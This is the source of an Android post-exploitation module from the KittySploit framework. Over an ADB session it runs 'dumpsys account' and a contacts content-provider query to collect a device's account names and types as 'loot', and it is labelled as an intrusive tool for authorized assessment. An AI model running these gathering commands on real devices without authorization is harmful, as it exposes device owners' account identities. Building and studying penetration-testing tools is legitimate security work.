#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Account manager snapshot via dumpsys and content resolver."""

from kittysploit import *
from lib.post.adb.session import AdbSessionMixin


class Module(Post, AdbSessionMixin):
    __info__ = {
        "name": "ADB Accounts Snapshot",
        "description": "Dump AccountManager state and list account types (authorized assessment)",
        "author": "KittySploit Team",
        "session_type": SessionType.ANDROID,
        "tags": ["android", "adb", "accounts", "gather", "post"],
        "agent": {"risk": "intrusive", "approval_required": True, "produces": ["loot"]},
    }

    max_lines = OptInteger(80, "Max lines from dumpsys account", False)

    def run(self):
        dump = self.adb_run("dumpsys account")
        lines = dump.splitlines()[: max(10, int(self.max_lines or 80))]

        print_info("=" * 80)
        print_status("AccountManager snapshot")
        if lines:
            print_info("\n".join(lines)[:5000])
        else:
            print_warning("dumpsys account empty")

        types = self.adb_run(
            "content query --uri content://com.android.contacts/groups_accounts --projection account_name:account_type"
        )
        if types.strip():
            print_info("--- content resolver accounts (preview) ---")
            print_info(types.strip()[:3000])

        print_success("Accounts snapshot complete")
        return True